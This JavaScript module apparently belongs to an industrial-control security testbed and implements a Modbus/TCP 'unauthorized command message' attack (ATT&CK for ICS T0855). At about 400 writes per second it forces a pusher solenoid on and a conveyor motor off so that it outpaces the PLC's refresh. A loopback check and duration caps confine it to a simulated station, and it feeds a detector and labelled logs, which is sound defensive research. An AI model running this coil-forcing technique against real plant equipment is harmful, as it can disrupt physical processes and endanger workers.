// a2.js - A2: Unauthorized Command Message (ATT&CK for ICS T0855).
//
// The attacker opens its own Modbus/TCP connection to the remote I/O station
// and writes the field outputs directly, racing the PLC's polling. It forces
// SOL_PUSH (coil 2) ON and MC_FWD (coil 0) OFF with FC5 (Write Single Coil):
// the pusher fires and the belt motor is cut. While sustained, a good (A-grade)
// box that should pass straight through gets shoved off, and the line stalls.
//
// The PLC rewrites both coils every scan, so the attacker must keep writing to
// hold them - that race is exactly what the detector and process log show.
//
// Two drivers share one client:
//   - step(): one deterministic write pair, for the virtual-clock test mode.
//   - runLive(): a wall-clock loop, bounded by caps, for `npm run ot`.
import { createMaster } from '../server/modbus-client.js';
import { assertLoopback, clampDuration, CAPS } from './guard.js';

export const META = Object.freeze({
  id: 'A2',
  technique: 'T0855',
  name: 'Unauthorized Command Message',
  target: 'io-station',
  impact: 'forces SOL_PUSH on / MC_FWD off; good boxes diverted, line stalls',
});

// Coil addresses on the I/O station (see ot/modbus-map.md 2-2).
const COIL_MC_FWD = 0;
const COIL_SOL_PUSH = 2;

/**
 * Open an attacker client against the I/O station.
 * @param {object} opts
 * @param {number} opts.port - I/O station port (must be loopback host).
 * @param {string} [opts.host='127.0.0.1']
 */
export async function connectA2({ port, host = '127.0.0.1' } = {}) {
  assertLoopback(host);
  const master = createMaster({ unitId: 1 });
  await master.connect(port, host);

  let writes = 0;

  return {
    meta: META,
    get localPort() {
      return master.localPort;
    },
    get writes() {
      return writes;
    },
    /** One forcing write pair: SOL_PUSH on, MC_FWD off. */
    async step() {
      await master.writeSingleCoil(COIL_SOL_PUSH, true);
      await master.writeSingleCoil(COIL_MC_FWD, false);
      writes += 2;
    },
    async close() {
      await master.close();
    },
  };
}

/**
 * Live (wall-clock) A2 run. Forces the coils every intervalMs for durationMs,
 * both clamped to the caps. Records a label row if a label log is given.
 * Returns { done, stop }: await done, or call stop() to end early.
 */
// The PLC's I/O loop rewrites ALL coils (FC15) every poll (~100 /s), so to HOLD
// the forced state the attacker must out-write that refresh. We pace to a target
// write rate (default ~400 steps/s, a few writes per PLC poll) using setImmediate
// yields rather than setTimeout - on Windows setTimeout floors at ~15 ms, which
// would let the PLC win. Paced, not back-to-back, so it is a sustained command,
// not a flood; still bounded by the caps.
export function runLive({ port, host = '127.0.0.1', durationMs = 8_000, rateHz = 400, labels = null, onWrite = null } = {}) {
  const dur = clampDuration(durationMs);
  const stepMs = 1000 / Math.max(1, Math.min(2000, Number(rateHz) || 400));
  let stopped = false;
  let client = null;
  let labelRow = null;

  const done = (async () => {
    client = await connectA2({ port, host });
    labelRow = labels?.start(META.id, META.technique, META.target, META.name) ?? null;
    const deadline = Date.now() + dur;
    let next = Date.now();
    try {
      while (!stopped && Date.now() < deadline && client.writes < CAPS.maxRequests) {
        await client.step();
        onWrite?.(client.writes);
        next += stepMs;
        // Yield to the event loop until the next slot, without setTimeout's
        // coarse Windows granularity. Keeps stop() and socket I/O responsive.
        while (!stopped && Date.now() < next && Date.now() < deadline) {
          await new Promise((r) => setImmediate(r));
        }
      }
    } finally {
      labels?.end(labelRow, `${client.writes} writes`);
      await client.close();
    }
    return { writes: client.writes };
  })();

  return {
    done,
    stop() {
      stopped = true;
    },
  };
}
